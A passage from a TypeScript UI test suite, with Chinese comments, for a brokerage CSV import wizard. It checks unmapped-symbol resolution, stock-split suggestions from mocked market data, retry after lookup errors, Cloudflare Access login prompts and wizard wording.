              date: '2025-06-11',
              actionKind: 'split',
              ratioNumerator: 4,
              ratioDenominator: 1,
            },
          ],
          errors: [],
        });

        const accountId = await addInvestmentAccount(
          {
            name: 'A',
            initialCapitalTwd: 500000,
            initialCapitalDate: '2025-01-01',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        const accounts = await investmentDb.accounts.toArray();

        const mountRes = mountControllableWizardModal({ accounts });
        activeCleanups.push(mountRes.cleanup);
        await flushAsync(80);

        const fileInput = await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'cathay_sec_tw_csv',
        );

        // 兩檔未對應標的：元大台灣50（分割前買入 1500 股、分割後兩度各賣出 3000 股）與 範例未掛牌B
        const cathayCsv = [
          CATHAY_HEADER,
          '元大台灣50,2025/02/03,1500,-150020,現股買,100,150000,20,0,0,0,0,0,ORD01,TWD',
          '範例未掛牌B,2025/03/05,100,-5010,現股買,50,5000,10,0,0,0,0,0,ORD02,TWD',
          '元大台灣50,2026/06/24,3000,149950,現股賣,50,150000,20,30,0,0,0,0,ORD03,TWD',
          '元大台灣50,2026/06/26,3000,149950,現股賣,50,150000,20,30,0,0,0,0,ORD04,TWD',
        ].join('\n');

        dispatchFileUpload(fileInput, new File([cathayCsv], 'cathay-multi-unresolved.csv', { type: 'text/csv' }));
        await flushAsync(140);

        // 1. 先補填 元大台灣50 -> 0050（此時 範例未掛牌B 仍未補填）
        const input0050 = mountRes.container.querySelector(
          '[data-testid="unresolved-symbol-input-元大台灣50"]',
        ) as HTMLInputElement | null;
        expect(input0050, '應顯示元大台灣50補填輸入框').not.toBeNull();
        input0050!.value = '0050';
        input0050!.dispatchEvent(new Event('input', { bubbles: true }));
        input0050!.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(40);

        const apply0050Btn = mountRes.container.querySelector(
          '[data-testid="unresolved-symbol-apply-元大台灣50"]',
        ) as HTMLButtonElement | null;
        expect(apply0050Btn).not.toBeNull();
        apply0050Btn!.click();
        await flushAsync(140);

        // 驗證：即使還有其他未對應標的，0050 仍立即觸發分割查詢、顯示建議且解除 OVERSOLD_LOT
        expect(splitsSpy).toHaveBeenCalled();
        const splitsPanel = mountRes.container.querySelector('[data-testid="split-suggestions-panel"]');
        expect(splitsPanel, '補填 0050 後應立即顯示歷史分割建議面板').not.toBeNull();
        expect(splitsPanel!.textContent).toContain('0050');
        expect(splitsPanel!.textContent).toContain('2025-06-11');
        expect(mountRes.container.textContent).not.toContain('OVERSOLD_LOT');

        // 2. 使用者微調 0050 分割比例（例如分子調整為 5），再補填第二檔 範例未掛牌B
        const ratioInputs = Array.from(splitsPanel!.querySelectorAll<HTMLInputElement>('input[type="number"]'));
        expect(ratioInputs.length).toBeGreaterThanOrEqual(2);
        ratioInputs[0].value = '5';
        ratioInputs[0].dispatchEvent(new Event('input', { bubbles: true }));
        ratioInputs[0].dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(80);

        const inputB = mountRes.container.querySelector(
          '[data-testid="unresolved-symbol-input-範例未掛牌B"]',
        ) as HTMLInputElement | null;
        expect(inputB).not.toBeNull();
        inputB!.value = '9902';
        inputB!.dispatchEvent(new Event('input', { bubbles: true }));
        inputB!.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(40);

        const applyBBtn = mountRes.container.querySelector(
          '[data-testid="unresolved-symbol-apply-範例未掛牌B"]',
        ) as HTMLButtonElement | null;
        expect(applyBBtn).not.toBeNull();
        applyBBtn!.click();
        await flushAsync(140);

        // 驗證先前微調的分子 5 仍被保留且可成功寫入
        const updatedRatioInputs = Array.from(
          mountRes.container
            .querySelector('[data-testid="split-suggestions-panel"]')!
            .querySelectorAll<HTMLInputElement>('input[type="number"]'),
        );
        expect(updatedRatioInputs[0].value).toBe('5');
        expect(mountRes.container.textContent).not.toContain('OVERSOLD_LOT');

        const confirmBtn =
          findButton(mountRes.container, '確認匯入', '[data-testid="btn-commit-import"]') ??
          findButton(mountRes.container, '開始匯入') ??
          findButton(mountRes.container, '寫入');
        expect(confirmBtn).not.toBeNull();
        expect(confirmBtn!.disabled).toBe(false);
      });

      it('分割查詢回傳部分標的 errors 時應顯示非阻斷提醒且不鎖死後續重試', async () => {
        marketApi.clearTwSymbolDirectoryCache();
        vi.spyOn(marketApi, 'fetchTwSymbolDirectory').mockResolvedValue({
          ok: true,
          statusKind: 'ok',
          message: '',
          items: [
            { symbol: '0050', name: '元大台灣50', assetType: 'tw_etf', market: 'TWSE' },
          ],
          errors: [],
        });

        const splitsSpy = vi
          .spyOn(marketApi, 'fetchMarketSplits')
          .mockResolvedValueOnce({
            ok: true,
            statusKind: 'ok',
            message: '',
            splits: [],
            errors: [{ symbol: '0050', error: 'Yahoo Finance 查詢逾時' }],
          })
          .mockResolvedValueOnce({
            ok: true,
            statusKind: 'ok',
            message: '',
            splits: [
              {
                symbol: '0050',
                date: '2025-06-11',
                actionKind: 'split',
                ratioNumerator: 4,
                ratioDenominator: 1,
              },
            ],
            errors: [],
          });

        const accountId = await addInvestmentAccount(
          {
            name: 'A',
            initialCapitalTwd: 500000,
            initialCapitalDate: '2025-01-01',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        const accounts = await investmentDb.accounts.toArray();

        const mountRes = mountControllableWizardModal({ accounts });
        activeCleanups.push(mountRes.cleanup);
        await flushAsync(80);

        const fileInput = await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'cathay_sec_tw_csv',
        );

        const csv = [
          CATHAY_HEADER,
          '元大台灣50,2025/02/03,1000,-100020,現股買,100,100000,20,0,0,0,0,0,ERR01,TWD',
          '範例未掛牌C,2025/03/05,100,-5010,現股買,50,5000,10,0,0,0,0,0,ERR02,TWD',
          '元大台灣50,2026/06/24,3000,149950,現股賣,50,150000,20,30,0,0,0,0,ERR03,TWD',
        ].join('\n');

        dispatchFileUpload(fileInput, new File([csv], 'cathay-split-error-retry.csv', { type: 'text/csv' }));
        await flushAsync(140);

        // 首次查詢 0050 失敗，應顯示含 0050 之非阻斷提醒訊息
        const splitsPanel = mountRes.container.querySelector('[data-testid="split-suggestions-panel"]');
        expect(splitsPanel, '查詢回傳 errors 時應顯示建議面板與非阻斷提醒').not.toBeNull();
        expect(splitsPanel!.textContent).toContain('0050');
        expect(splitsPanel!.textContent).toMatch(/無法取得|手動補登/);

        // 補填另一檔未對應標的後重試，不應被前次失敗簽章鎖死，應能順利取得 0050 分割建議並解除超賣
        const inputC = mountRes.container.querySelector(
          '[data-testid="unresolved-symbol-input-範例未掛牌C"]',
        ) as HTMLInputElement | null;
        expect(inputC).not.toBeNull();
        inputC!.value = '9903';
        inputC!.dispatchEvent(new Event('input', { bubbles: true }));
        inputC!.dispatchEvent(new Event('change', { bubbles: true }));
        await flushAsync(40);

        const applyCBtn = mountRes.container.querySelector(
          '[data-testid="unresolved-symbol-apply-範例未掛牌C"]',
        ) as HTMLButtonElement | null;
        applyCBtn!.click();
        await flushAsync(140);

        expect(splitsSpy).toHaveBeenCalledTimes(2);
        expect(mountRes.container.textContent).toContain('2025-06-11');
        expect(mountRes.container.textContent).not.toContain('OVERSOLD_LOT');
      });

      it('國泰 CSV 步驟三若 Cloudflare Access 尚未登入或授權過期，應顯示登入提示與前往登入按鈕', async () => {
        marketApi.clearTwSymbolDirectoryCache();
        vi.spyOn(marketApi, 'fetchTwSymbolDirectory').mockResolvedValue({
          ok: false,
          statusKind: 'auth_required',
          message: '尚未通過 Cloudflare Access 登入或授權已過期，請重新登入後再同步最新公開行情。',
          items: [],
          errors: [],
        });

        const accountId = await addInvestmentAccount(
          {
            name: 'A',
            initialCapitalTwd: 500000,
            initialCapitalDate: '2025-01-01',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        const accounts = await investmentDb.accounts.toArray();

        const mountRes = mountControllableWizardModal({ accounts });
        activeCleanups.push(mountRes.cleanup);
        await flushAsync(80);

        // 步驟 1、2 不應提前出現 Access 登入提示
        expect(mountRes.container.querySelector('[data-testid="import-access-auth-prompt"]')).toBeNull();

        await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'cathay_sec_tw_csv',
        );
        await flushAsync(100);

        const promptEl = mountRes.container.querySelector('[data-testid="import-access-auth-prompt"]');
        const loginBtn = mountRes.container.querySelector('[data-testid="btn-import-access-login"]');
        expect(promptEl, '步驟三應顯示 Cloudflare Access 登入提示卡片').not.toBeNull();
        expect(loginBtn, '步驟三應提供前往 Cloudflare Access 登入按鈕').not.toBeNull();
      });

      it('管理 #4：精靈標題為「匯入外部交易明細」，步驟 1 不含範本下載且步驟 3 不含編碼提示副標', async () => {
        const accountId = await addInvestmentAccount(
          {
            name: '精靈文案帳戶',
            initialCapitalTwd: 500000,
            initialCapitalDate: '2025-01-01',
            createdAt: Date.now(),
            updatedAt: Date.now(),
          },
          investmentDb,
        );
        const accounts = await investmentDb.accounts.toArray();

        const mountRes = mountControllableWizardModal({ accounts });
        activeCleanups.push(mountRes.cleanup);
        await flushAsync(80);

        expect(mountRes.container.textContent).toContain('匯入外部交易明細');
        expect(mountRes.container.textContent).not.toContain('需要標準格式範本');
        expect(
          mountRes.container.querySelector('[data-testid="btn-download-csv-template"]'),
        ).toBeNull();

        await advanceWizardToUploadStep(
          mountRes.container,
          accountId,
          'sand_dollar_csv',
        );
        await flushAsync(60);

        expect(mountRes.container.textContent).not.toContain(
          '選取 CSV 交易檔案（自動支援 UTF-8 / Big5 編碼與民國／西元日期）',
        );
      });
    });
  });
});
